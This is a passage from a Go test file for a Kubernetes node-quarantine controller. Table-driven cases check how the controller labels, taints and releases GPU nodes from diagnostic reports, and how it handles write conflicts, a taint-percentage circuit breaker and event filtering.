			jobs:       []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			report:     qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionFalse, sidecar.ReasonNoRecoveryNeeded),
			wantLabels: quarantinedLabels(""),
			wantCond:   &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(label), Message: "failed diagnostics: gpu-health"},
			wantWrites: 2,
			wantEvent:  "Warning NodeQuarantined",
		},
		{
			name:       "passed_report_releases_and_keeps_foreign_taint",
			node:       qNodeObj(quarantinedLabels("RebootOS"), cmdAnnotation, qForeignTaint, qTaint(corev1.TaintEffectNoSchedule)),
			jobs:       []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, noSched)},
			report:     qReport(accelhealthv1alpha1.OutcomePassed, metav1.ConditionFalse, sidecar.ReasonNoRecoveryNeeded, qQuarantinedCond(metav1.ConditionTrue, string(noSched), failedMsg)),
			wantLabels: qTargetLabels,
			wantTaints: []corev1.Taint{qForeignTaint},
			wantCond: &metav1.Condition{
				Status: metav1.ConditionFalse, Reason: accelhealthv1alpha1.ReasonQuarantineReleased, Message: "All diagnostics passed",
			},
			wantWrites: 2,
			wantEvent:  "Normal NodeReleased",
		},
		{
			name:            "manually_removed_label_and_taint_are_reapplied",
			node:            qNodeObj(qTargetLabels, cmdAnnotation),
			jobs:            []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, noSched)},
			report:          quarantinedReport(accelhealthv1alpha1.OutcomeFailed, noSched),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantTaints:      []corev1.Taint{qTaint(corev1.TaintEffectNoSchedule)},
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(noSched), Message: failedMsg},
			wantWrites:      1,
			wantEvent:       "Warning NodeQuarantined",
		},
		{
			name:       "deleted_job_releases_quarantine",
			node:       qNodeObj(quarantinedLabels("RebootOS"), cmdAnnotation, qTaint(corev1.TaintEffectNoSchedule)),
			jobs:       nil,
			report:     quarantinedReport(accelhealthv1alpha1.OutcomeFailed, noSched),
			wantLabels: qTargetLabels,
			wantCond: &metav1.Condition{
				Status: metav1.ConditionFalse, Reason: accelhealthv1alpha1.ReasonQuarantineReleased,
				Message: "No Passive DiagnosticJob with quarantineActions selects this node",
			},
			wantWrites: 2,
			wantEvent:  "Normal NodeReleased",
		},
		{
			name:       "job_being_deleted_is_ignored",
			node:       qNodeObj(quarantinedLabels("RebootOS"), cmdAnnotation),
			jobs:       []*accelhealthv1alpha1.DiagnosticJob{deleting},
			report:     qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"),
			wantLabels: qTargetLabels,
			wantWrites: 1,
			wantEvent:  "Normal NodeReleased",
		},
		{
			name:       "node_relabeled_out_of_selector_releases_quarantine",
			node:       qNodeObj(map[string]string{"cloud.google.com/gke-accelerator": "nvidia-gb200", accelhealthv1alpha1.LabelUnhealthy: "true"}, nil),
			jobs:       []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			report:     qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"),
			wantLabels: map[string]string{"cloud.google.com/gke-accelerator": "nvidia-gb200"},
			wantWrites: 1,
			wantEvent:  "Normal NodeReleased",
		},
		{
			name:            "strongest_action_wins_and_non_passive_jobs_are_ignored",
			node:            qNodeObj(qTargetLabels, nil),
			jobs:            []*accelhealthv1alpha1.DiagnosticJob{qJob("a", passive, label), qJob("b", passive, prefer), qJob("c", accelhealthv1alpha1.DiagnosticJobTypeOnDemand, noSched)},
			report:          qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantTaints:      []corev1.Taint{qTaint(corev1.TaintEffectPreferNoSchedule)},
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(prefer), Message: failedMsg},
			wantWrites:      2,
			wantEvent:       "Warning NodeQuarantined Applied TaintPreferNoSchedule quarantine",
		},
		{
			// Job b asks for a taint, but only job a's Diagnostic failed, so the Node gets job a's Label.
			name: "job_whose_diagnostics_pass_adds_no_taint",
			node: qNodeObj(qTargetLabels, nil),
			jobs: []*accelhealthv1alpha1.DiagnosticJob{
				qJob("a", passive, label),
				qPassiveJob("b", noSched, func(j *accelhealthv1alpha1.DiagnosticJob) {
					j.Spec.Diagnostics = []accelhealthv1alpha1.DiagnosticReferenceSpec{{Name: qOldDiag}}
				}),
			},
			report: func() *accelhealthv1alpha1.DiagnosticReport {
				r := qReportWith(qResult(qDiag, accelhealthv1alpha1.OutcomeFailed), qResult(qOldDiag, accelhealthv1alpha1.OutcomePassed))
				r.Status.Conditions = []metav1.Condition{qRecoveryCond(metav1.ConditionTrue, "RebootOS")}
				return r
			}(),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(label), Message: failedMsg},
			wantWrites:      2,
			wantEvent:       "Warning NodeQuarantined Applied Label quarantine",
		},
		{
			name:            "already_quarantined_node_makes_no_writes",
			node:            qNodeObj(quarantinedLabels("RebootOS"), cmdAnnotation),
			jobs:            []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			report:          quarantinedReport(accelhealthv1alpha1.OutcomeFailed, label),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(label), Message: failedMsg},
		},
		{
			name:            "quarantine_taint_before_newer_taints_is_left_in_place",
			node:            qNodeObj(quarantinedLabels("RebootOS"), cmdAnnotation, qTaint(corev1.TaintEffectNoSchedule), qForeignTaint),
			jobs:            []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, noSched)},
			report:          quarantinedReport(accelhealthv1alpha1.OutcomeFailed, noSched),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantTaints:      []corev1.Taint{qTaint(corev1.TaintEffectNoSchedule), qForeignTaint},
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(noSched), Message: failedMsg},
		},
		{
			name:            "taint_downgrade_to_label_removes_only_the_quarantine_taint",
			node:            qNodeObj(quarantinedLabels("RebootOS"), cmdAnnotation, qTaint(corev1.TaintEffectNoSchedule), qForeignTaint),
			jobs:            []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			report:          quarantinedReport(accelhealthv1alpha1.OutcomeFailed, noSched),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantTaints:      []corev1.Taint{qForeignTaint},
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(label), Message: failedMsg},
			wantWrites:      2,
			wantEvent:       "Normal QuarantineUpdated Updated Label quarantine",
		},
		{
			name:            "policy_change_applies_without_a_decisive_result",
			node:            qNodeObj(quarantinedLabels("RebootOS"), cmdAnnotation, qTaint(corev1.TaintEffectNoSchedule)),
			jobs:            []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			report:          qReport(accelhealthv1alpha1.OutcomeUnknown, "", "", qQuarantinedCond(metav1.ConditionTrue, string(noSched), failedMsg)),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(label), Message: failedMsg},
			wantWrites:      2,
			wantEvent:       "Normal QuarantineUpdated Updated Label quarantine",
		},
		{
			name:            "missing_report_keeps_quarantine_and_applies_policy",
			node:            qNodeObj(quarantinedLabels(""), cmdAnnotation),
			jobs:            []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, noSched)},
			wantLabels:      quarantinedLabels(""),
			wantAnnotations: cmdAnnotation,
			wantTaints:      []corev1.Taint{qTaint(corev1.TaintEffectNoSchedule)},
			wantWrites:      1,
			wantEvent:       "Normal QuarantineUpdated Updated TaintNoSchedule quarantine",
		},
		{
			name: "failed_result_of_an_unreferenced_diagnostic_does_not_keep_quarantine",
			node: qNodeObj(quarantinedLabels(""), cmdAnnotation),
			jobs: []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			report: func() *accelhealthv1alpha1.DiagnosticReport {
				r := qReportWith(qResult(qDiag, accelhealthv1alpha1.OutcomePassed), qResult(qOldDiag, accelhealthv1alpha1.OutcomeFailed))
				r.Status.Conditions = []metav1.Condition{qQuarantinedCond(metav1.ConditionTrue, string(label), "failed diagnostics: "+qOldDiag)}
				return r
			}(),
			wantLabels: qTargetLabels,
			wantCond: &metav1.Condition{
				Status: metav1.ConditionFalse, Reason: accelhealthv1alpha1.ReasonQuarantineReleased, Message: "All diagnostics passed",
			},
			wantWrites: 2,
			wantEvent:  "Normal NodeReleased",
		},
		{
			// A job without quarantineActions runs qOldDiag on the same Node. Its failure and the
			// RecoveryRecommended its sidecar wrote must not keep the Node quarantined.
			name: "recovery_recommended_from_a_job_without_actions_does_not_keep_quarantine",
			node: qNodeObj(quarantinedLabels("RebootOS"), cmdAnnotation),
			jobs: []*accelhealthv1alpha1.DiagnosticJob{
				qJob("job", passive, label),
				qPassiveJob("observe", "", func(j *accelhealthv1alpha1.DiagnosticJob) {
					j.Spec.Diagnostics = []accelhealthv1alpha1.DiagnosticReferenceSpec{{Name: qOldDiag}}
				}),
			},
			report: func() *accelhealthv1alpha1.DiagnosticReport {
				r := qReportWith(qResult(qDiag, accelhealthv1alpha1.OutcomePassed), qResult(qOldDiag, accelhealthv1alpha1.OutcomeFailed))
				r.Status.Conditions = []metav1.Condition{
					qRecoveryCond(metav1.ConditionTrue, "RebootOS"),
					qQuarantinedCond(metav1.ConditionTrue, string(label), failedMsg),
				}
				return r
			}(),
			wantLabels: qTargetLabels,
			wantCond: &metav1.Condition{
				Status: metav1.ConditionFalse, Reason: accelhealthv1alpha1.ReasonQuarantineReleased, Message: "All diagnostics passed",
			},
			wantWrites: 2,
			wantEvent:  "Normal NodeReleased",
		},
		{
			name: "invalid_target_selector_keeps_quarantine",
			node: qNodeObj(quarantinedLabels(""), nil),
			jobs: []*accelhealthv1alpha1.DiagnosticJob{qPassiveJob("typo", label, func(j *accelhealthv1alpha1.DiagnosticJob) {
				j.Spec.Target.LabelSelector.MatchExpressions = []metav1.LabelSelectorRequirement{{Key: "a", Operator: "Bogus"}}
			})},
			report:     qReport(accelhealthv1alpha1.OutcomePassed, "", ""),
			wantLabels: quarantinedLabels(""),
		},
		{
			name: "recovery_recommended_without_results_makes_no_writes",
			node: qNodeObj(qTargetLabels, nil),
			jobs: []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			report: func() *accelhealthv1alpha1.DiagnosticReport {
				r := qReportWith()
				r.Status.Conditions = []metav1.Condition{qRecoveryCond(metav1.ConditionTrue, "RebootOS")}
				return r
			}(),
			wantLabels: qTargetLabels,
		},
		{
			name: "selector_excluding_own_label_does_not_release_its_quarantine",
			node: qNodeObj(quarantinedLabels("RebootOS"), cmdAnnotation),
			jobs: []*accelhealthv1alpha1.DiagnosticJob{qPassiveJob("job", label, func(j *accelhealthv1alpha1.DiagnosticJob) {
				j.Spec.Target.LabelSelector.MatchExpressions = []metav1.LabelSelectorRequirement{{
					Key: accelhealthv1alpha1.LabelUnhealthy, Operator: metav1.LabelSelectorOpDoesNotExist,
				}}
			})},
			report:          quarantinedReport(accelhealthv1alpha1.OutcomeFailed, label),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(label), Message: failedMsg},
		},
		{
			name: "selector_requiring_own_label_never_applies",
			node: qNodeObj(quarantinedLabels("RebootOS"), cmdAnnotation),
			jobs: []*accelhealthv1alpha1.DiagnosticJob{
				qJob("job", passive, label),
				qPassiveJob("deep", noSched, func(j *accelhealthv1alpha1.DiagnosticJob) {
					j.Spec.Target.LabelSelector = &metav1.LabelSelector{MatchLabels: map[string]string{accelhealthv1alpha1.LabelUnhealthy: "true"}}
				}),
			},
			report:          quarantinedReport(accelhealthv1alpha1.OutcomeFailed, label),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(label), Message: failedMsg},
		},
		{
			name:            "diagnostic_selector_reference_counts_matching_diagnostics",
			node:            qNodeObj(qTargetLabels, nil),
			jobs:            []*accelhealthv1alpha1.DiagnosticJob{qPassiveJob("job", label, diagSelector("t1"))},
			extra:           []client.Object{tier1Diag},
			report:          qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"),
			wantLabels:      quarantinedLabels("RebootOS"),
			wantAnnotations: cmdAnnotation,
			wantCond:        &metav1.Condition{Status: metav1.ConditionTrue, Reason: string(label), Message: failedMsg},
			wantWrites:      2,
			wantEvent:       "Warning NodeQuarantined",
		},
		{
			name:       "diagnostic_selector_reference_ignores_other_diagnostics",
			node:       qNodeObj(qTargetLabels, nil),
			jobs:       []*accelhealthv1alpha1.DiagnosticJob{qPassiveJob("job", label, diagSelector("t2"))},
			extra:      []client.Object{tier1Diag},
			report:     qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"),
			wantLabels: qTargetLabels,
		},
		{
			name:       "healthy_node_never_quarantined_makes_no_writes",
			node:       qNodeObj(qTargetLabels, nil, qForeignTaint),
			jobs:       []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			report:     qReport(accelhealthv1alpha1.OutcomePassed, metav1.ConditionFalse, sidecar.ReasonNoRecoveryNeeded),
			wantLabels: qTargetLabels,
			wantTaints: []corev1.Taint{qForeignTaint},
		},
		{
			name:       "unknown_outcome_leaves_quarantine_unchanged",
			node:       qNodeObj(quarantinedLabels(""), nil),
			jobs:       []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			report:     qReport(accelhealthv1alpha1.OutcomeUnknown, "", ""),
			wantLabels: quarantinedLabels(""),
		},
		{
			name:       "missing_report_makes_no_writes",
			node:       qNodeObj(qTargetLabels, nil),
			jobs:       []*accelhealthv1alpha1.DiagnosticJob{qJob("job", passive, label)},
			wantLabels: qTargetLabels,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			objs := append([]client.Object{tc.node}, tc.extra...)
			for _, j := range tc.jobs {
				objs = append(objs, j)
			}
			if tc.report != nil {
				objs = append(objs, tc.report)
			}
			writes := 0
			c := newQuarantineClient(t, countingFuncs(&writes), objs...)
			recorder := record.NewFakeRecorder(10)
			r := &NodeQuarantineReconciler{Client: c, Recorder: recorder}

			if res := reconcileNode(t, r, qNode); res != (ctrl.Result{}) {
				t.Errorf("Reconcile() result = %+v, want empty", res)
			}
			if writes != tc.wantWrites {
				t.Errorf("writes = %d, want %d", writes, tc.wantWrites)
			}

			var node corev1.Node
			if err := c.Get(context.Background(), types.NamespacedName{Name: qNode}, &node); err != nil {
				t.Fatalf("Get(Node) unexpected error: %v", err)
			}
			if !maps.Equal(tc.wantLabels, node.Labels) {
				t.Errorf("Node labels = %v, want %v", node.Labels, tc.wantLabels)
			}
			if !maps.Equal(tc.wantAnnotations, node.Annotations) {
				t.Errorf("Node annotations = %v, want %v", node.Annotations, tc.wantAnnotations)
			}
			if diff := cmp.Diff(tc.wantTaints, node.Spec.Taints); diff != "" {
				t.Errorf("Node taints mismatch (-want +got):\n%s", diff)
			}

			if tc.report != nil {
				got := getQuarantinedCond(t, c)
				switch {
				case tc.wantCond == nil && got != nil:
					t.Errorf("Quarantined condition = %+v, want none", got)
				case tc.wantCond != nil && got == nil:
					t.Errorf("Quarantined condition missing, want %+v", tc.wantCond)
				case tc.wantCond != nil:
					if got.Status != tc.wantCond.Status || got.Reason != tc.wantCond.Reason || got.Message != tc.wantCond.Message {
						t.Errorf("Quarantined condition = %s/%s %q, want %s/%s %q",
							got.Status, got.Reason, got.Message, tc.wantCond.Status, tc.wantCond.Reason, tc.wantCond.Message)
					}
				}
				var rep accelhealthv1alpha1.DiagnosticReport
				if err := c.Get(context.Background(), types.NamespacedName{Name: qNode}, &rep); err != nil {
					t.Fatalf("Get(DiagnosticReport) unexpected error: %v", err)
				}
				hadRecovery := meta.FindStatusCondition(tc.report.Status.Conditions, accelhealthv1alpha1.ReportConditionRecoveryRecommended) != nil
				hasRecovery := meta.FindStatusCondition(rep.Status.Conditions, accelhealthv1alpha1.ReportConditionRecoveryRecommended) != nil
				if hadRecovery && !hasRecovery {
					t.Errorf("RecoveryRecommended condition was dropped by the status patch")
				}
			}

			var events []string
			for len(recorder.Events) > 0 {
				events = append(events, <-recorder.Events)
			}
			switch {
			case tc.wantEvent == "" && len(events) != 0:
				t.Errorf("events = %v, want none", events)
			case tc.wantEvent != "" && (len(events) != 1 || !strings.HasPrefix(events[0], tc.wantEvent)):
				t.Errorf("events = %v, want one starting with %q", events, tc.wantEvent)
			}
		})
	}
}

func TestQuarantineReconcileWriteErrors(t *testing.T) {
	t.Parallel()
	conflict := func(obj client.Object) error {
		return apierrors.NewConflict(corev1.Resource("nodes"), obj.GetName(), fmt.Errorf("the object has been modified"))
	}
	tests := []struct {
		name          string
		funcs         interceptor.Funcs
		wantResult    ctrl.Result
		wantUnhealthy bool
	}{
		{
			name: "node_patch_conflict_requeues",
			funcs: interceptor.Funcs{Patch: func(ctx context.Context, c client.WithWatch, obj client.Object, patch client.Patch, opts ...client.PatchOption) error {
				// Simulate another writer (e.g. kubelet) updating the Node first.
				var latest corev1.Node
				if err := c.Get(ctx, client.ObjectKeyFromObject(obj), &latest); err != nil {
					return err
				}
				latest.Annotations = map[string]string{"other": "writer"}
				if err := c.Update(ctx, &latest); err != nil {
					return err
				}
				return c.Patch(ctx, obj, patch, opts...)
			}},
			wantResult: ctrl.Result{RequeueAfter: quarantineConflictRequeueDelay},
		},
		{
			name: "report_status_patch_conflict_requeues",
			funcs: interceptor.Funcs{SubResourcePatch: func(_ context.Context, _ client.Client, _ string, obj client.Object, _ client.Patch, _ ...client.SubResourcePatchOption) error {
				return conflict(obj)
			}},
			wantResult:    ctrl.Result{RequeueAfter: quarantineConflictRequeueDelay},
			wantUnhealthy: true,
		},
		{
			name: "node_deleted_before_the_patch_is_ignored",
			funcs: interceptor.Funcs{Patch: func(_ context.Context, _ client.WithWatch, obj client.Object, _ client.Patch, _ ...client.PatchOption) error {
				return apierrors.NewNotFound(corev1.Resource("nodes"), obj.GetName())
			}},
		},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			c := newQuarantineClient(t, tc.funcs,
				qNodeObj(qTargetLabels, nil),
				qJob("job", accelhealthv1alpha1.DiagnosticJobTypePassive, accelhealthv1alpha1.ActionTaintNoSchedule),
				qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"))
			r := &NodeQuarantineReconciler{Client: c}
			if res := reconcileNode(t, r, qNode); res != tc.wantResult {
				t.Errorf("Reconcile() result = %+v, want %+v", res, tc.wantResult)
			}
			var node corev1.Node
			if err := c.Get(context.Background(), types.NamespacedName{Name: qNode}, &node); err != nil {
				t.Fatalf("Get(Node) unexpected error: %v", err)
			}
			if got := node.Labels[accelhealthv1alpha1.LabelUnhealthy] == "true"; got != tc.wantUnhealthy {
				t.Errorf("Node unhealthy label present = %v, want %v", got, tc.wantUnhealthy)
			}
			if r.tainted.Has(qNode) != tc.wantUnhealthy {
				t.Errorf("tainted set has %s = %v, want %v", qNode, r.tainted.Has(qNode), tc.wantUnhealthy)
			}
		})
	}
}

func TestQuarantineNodePredicate(t *testing.T) {
	t.Parallel()
	p := quarantineNodePredicate()
	base := qNodeObj(qTargetLabels, map[string]string{"other": "a"}, qForeignTaint)
	tests := []struct {
		name   string
		mutate func(n *corev1.Node)
		want   bool
	}{
		{name: "label_change", mutate: func(n *corev1.Node) { n.Labels["cloud.google.com/gke-accelerator"] = "nvidia-gb200" }, want: true},
		{name: "label_removed", mutate: func(n *corev1.Node) { delete(n.Labels, "cloud.google.com/gke-accelerator") }, want: true},
		{name: "command_annotation_added", mutate: func(n *corev1.Node) { n.Annotations[accelhealthv1alpha1.AnnotationRecommendedCommand] = "" }, want: true},
		{name: "quarantine_taint_added", mutate: func(n *corev1.Node) { n.Spec.Taints = append(n.Spec.Taints, qTaint(corev1.TaintEffectNoSchedule)) }, want: true},
		{name: "unrelated_annotation_change", mutate: func(n *corev1.Node) { n.Annotations["other"] = "b" }, want: false},
		{name: "foreign_taint_change", mutate: func(n *corev1.Node) { n.Spec.Taints = nil }, want: false},
		{name: "status_only_change", mutate: func(n *corev1.Node) { n.Status.NodeInfo.BootID = "boot-2" }, want: false},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			newNode := base.DeepCopy()
			tc.mutate(newNode)
			if got := p.Update(event.UpdateEvent{ObjectOld: base.DeepCopy(), ObjectNew: newNode}); got != tc.want {
				t.Errorf("Update() = %v, want %v", got, tc.want)
			}
		})
	}
	if !p.Create(event.CreateEvent{Object: base}) {
		t.Errorf("Create() = false, want true")
	}
	if !p.Delete(event.DeleteEvent{Object: base}) {
		t.Errorf("Delete() = false, want true so that the in-flight taint is forgotten")
	}
}

func TestQuarantineEventMappers(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	other := qNodeObj(map[string]string{"cloud.google.com/gke-accelerator": "nvidia-gb200"}, nil)
	other.Name = "cpu-node"
	c := fake.NewClientBuilder().WithScheme(newTestScheme(t)).WithObjects(qNodeObj(quarantinedLabels(""), nil), other).Build()
	r := &NodeQuarantineReconciler{Client: c}

	wantNode := []reconcile.Request{{NamespacedName: types.NamespacedName{Name: qNode}}}
	if diff := cmp.Diff(wantNode, r.nodesForJob(ctx, qJob("job", accelhealthv1alpha1.DiagnosticJobTypePassive))); diff != "" {
		t.Errorf("nodesForJob() mismatch (-want +got):\n%s", diff)
	}
	excludesOwnLabel := qPassiveJob("job", accelhealthv1alpha1.ActionLabel, func(j *accelhealthv1alpha1.DiagnosticJob) {
		j.Spec.Target.LabelSelector.MatchExpressions = []metav1.LabelSelectorRequirement{{
			Key: accelhealthv1alpha1.LabelUnhealthy, Operator: metav1.LabelSelectorOpDoesNotExist,
		}}
	})
	if diff := cmp.Diff(wantNode, r.nodesForJob(ctx, excludesOwnLabel)); diff != "" {
		t.Errorf("nodesForJob(selector excluding own label) mismatch (-want +got):\n%s", diff)
	}
	requiresOwnLabel := qPassiveJob("job", accelhealthv1alpha1.ActionLabel, func(j *accelhealthv1alpha1.DiagnosticJob) {
		j.Spec.Target.LabelSelector = &metav1.LabelSelector{MatchLabels: map[string]string{accelhealthv1alpha1.LabelUnhealthy: "true"}}
	})
	if got := r.nodesForJob(ctx, requiresOwnLabel); got != nil {
		t.Errorf("nodesForJob(selector requiring own label) = %v, want nil", got)
	}
	if got := r.nodesForJob(ctx, &accelhealthv1alpha1.DiagnosticJob{}); got != nil {
		t.Errorf("nodesForJob(no selector) = %v, want nil", got)
	}
	if diff := cmp.Diff(wantNode, reportToNodeRequest(ctx, qReport(accelhealthv1alpha1.OutcomePassed, "", ""))); diff != "" {
		t.Errorf("reportToNodeRequest() mismatch (-want +got):\n%s", diff)
	}
	if got := reportToNodeRequest(ctx, &accelhealthv1alpha1.DiagnosticReport{}); got != nil {
		t.Errorf("reportToNodeRequest(no node) = %v, want nil", got)
	}
}

// qOtherNode returns another Node with qTargetLabels plus extra labels, optionally already carrying the
// quarantine taint.
func qOtherNode(name string, tainted bool, extra ...string) *corev1.Node {
	n := qNodeObj(qTargetLabels, nil)
	n.Name = name
	n.UID = types.UID("uid-" + name)
	for i := 0; i+1 < len(extra); i += 2 {
		n.Labels[extra[i]] = extra[i+1]
	}
	if tainted {
		n.Labels[accelhealthv1alpha1.LabelUnhealthy] = "true"
		n.Spec.Taints = []corev1.Taint{qTaint(corev1.TaintEffectNoSchedule)}
	}
	return n
}

//gocyclo:ignore
func TestQuarantineReconcileTaintCircuitBreaker(t *testing.T) {
	t.Parallel()
	label, noSched := accelhealthv1alpha1.ActionLabel, accelhealthv1alpha1.ActionTaintNoSchedule
	failedMsg := "recovery recommended: RebootOS; failed diagnostics: gpu-health"

	tests := []struct {
		name          string
		action        accelhealthv1alpha1.QuarantineAction
		percent       int
		untainted     int      // other target Nodes without the quarantine taint
		tainted       int      // other target Nodes that already carry the quarantine taint
		inFlight      []string // Nodes this controller tainted that the cache has not observed yet
		nodeTaints    []corev1.Taint
		wantTaints    []corev1.Taint
		wantReason    string
		wantRetry     bool
		wantInTainted bool
	}{
		{
			name: "taint_applied_under_limit", action: noSched, percent: 10, untainted: 19,
			wantTaints: []corev1.Taint{qTaint(corev1.TaintEffectNoSchedule)}, wantReason: string(noSched), wantInTainted: true,
		},
		{
			name: "taint_held_back_at_limit", action: noSched, percent: 10, untainted: 17, tainted: 2,
			wantReason: accelhealthv1alpha1.ReasonTaintHeldBack, wantRetry: true,
		},
		{
			name: "in_flight_taints_count_toward_limit", action: noSched, percent: 10, untainted: 9, inFlight: []string{"other-0"},
			wantReason: accelhealthv1alpha1.ReasonTaintHeldBack, wantRetry: true,
		},
		{
			name: "node_holding_an_in_flight_slot_is_not_held_back_by_it", action: noSched, percent: 10, untainted: 8, tainted: 1,
			inFlight:   []string{qNode},
			wantTaints: []corev1.Taint{qTaint(corev1.TaintEffectNoSchedule)}, wantReason: string(noSched), wantInTainted: true,
		},
		{
			name: "small_job_still_allows_one_taint", action: noSched, percent: 10, untainted: 2,
			wantTaints: []corev1.Taint{qTaint(corev1.TaintEffectNoSchedule)}, wantReason: string(noSched), wantInTainted: true,
		},
		{
			name: "label_action_is_never_limited", action: label, percent: 10, untainted: 8, tainted: 1,
			wantReason: string(label),
		},
		{
			name: "changing_the_effect_of_an_existing_taint_is_not_limited", action: noSched, percent: 10, untainted: 8, tainted: 1,
			nodeTaints: []corev1.Taint{qTaint(corev1.TaintEffectPreferNoSchedule)},
			wantTaints: []corev1.Taint{qTaint(corev1.TaintEffectNoSchedule)}, wantReason: string(noSched),
		},
		{
			name: "hundred_percent_disables_the_limit", action: noSched, percent: 100, tainted: 1,
			wantTaints: []corev1.Taint{qTaint(corev1.TaintEffectNoSchedule)}, wantReason: string(noSched), wantInTainted: true,
		},
		{
			name: "zero_percent_uses_the_default_limit", action: noSched, percent: 0, untainted: 17, tainted: 2,
			wantReason: accelhealthv1alpha1.ReasonTaintHeldBack, wantRetry: true,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			objs := []client.Object{
				qNodeObj(qTargetLabels, nil, tc.nodeTaints...),
				qJob("job", accelhealthv1alpha1.DiagnosticJobTypePassive, tc.action),
				qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"),
			}
			for i := 0; i < tc.untainted; i++ {
				objs = append(objs, qOtherNode(fmt.Sprintf("other-%d", i), false))
			}
			for i := 0; i < tc.tainted; i++ {
				objs = append(objs, qOtherNode(fmt.Sprintf("tainted-%d", i), true))
			}
			c := newQuarantineClient(t, interceptor.Funcs{}, objs...)
			r := &NodeQuarantineReconciler{Client: c, MaxTaintedPercent: tc.percent, tainted: sets.New(tc.inFlight...)}

			res := reconcileNode(t, r, qNode)
			gotRetry := res.RequeueAfter >= quarantineTaintRetryDelay && res.RequeueAfter <= quarantineTaintRetryDelay*3/2
			if gotRetry != tc.wantRetry || (!tc.wantRetry && res != (ctrl.Result{})) {
				t.Errorf("Reconcile() result = %+v, want retry %v", res, tc.wantRetry)
			}

			var got corev1.Node
			if err := c.Get(context.Background(), types.NamespacedName{Name: qNode}, &got); err != nil {
				t.Fatalf("Get(Node) unexpected error: %v", err)
			}
			if got.Labels[accelhealthv1alpha1.LabelUnhealthy] != "true" {
				t.Errorf("Node labels = %v, want the unhealthy label", got.Labels)
			}
			if diff := cmp.Diff(tc.wantTaints, got.Spec.Taints); diff != "" {
				t.Errorf("Node taints mismatch (-want +got):\n%s", diff)
			}
			cond := getQuarantinedCond(t, c)
			if cond == nil || cond.Status != metav1.ConditionTrue || cond.Reason != tc.wantReason || cond.Message != failedMsg {
				t.Errorf("Quarantined condition = %+v, want True/%s %q", cond, tc.wantReason, failedMsg)
			}
			if got := r.tainted.Has(qNode); got != tc.wantInTainted {
				t.Errorf("tainted set has %s = %v, want %v", qNode, got, tc.wantInTainted)
			}
		})
	}
}

func TestQuarantineHeldBackNodeGetsTaintOnceASlotFrees(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	objs := []client.Object{
		qNodeObj(qTargetLabels, nil),
		qJob("job", accelhealthv1alpha1.DiagnosticJobTypePassive, accelhealthv1alpha1.ActionTaintNoSchedule),
		qReport(accelhealthv1alpha1.OutcomeFailed, metav1.ConditionTrue, "RebootOS"),
		qOtherNode("tainted-0", true),
	}
	for i := 0; i < 8; i++ {
		objs = append(objs, qOtherNode(fmt.Sprintf("other-%d", i), false))
	}
	c := newQuarantineClient(t, interceptor.Funcs{}, objs...)
	r := &NodeQuarantineReconciler{Client: c, MaxTaintedPercent: 10}

	if res := reconcileNode(t, r, qNode); res.RequeueAfter < quarantineTaintRetryDelay {
		t.Fatalf("Reconcile() result = %+v, want a held-back retry", res)
	}
	if cond := getQuarantinedCond(t, c); cond == nil || cond.Reason != accelhealthv1alpha1.ReasonTaintHeldBack {
		t.Fatalf("Quarantined condition = %+v, want reason %s", cond, accelhealthv1alpha1.ReasonTaintHeldBack)
	}

	// The tainted Node is released, which frees its slot.
	var freed corev1.Node
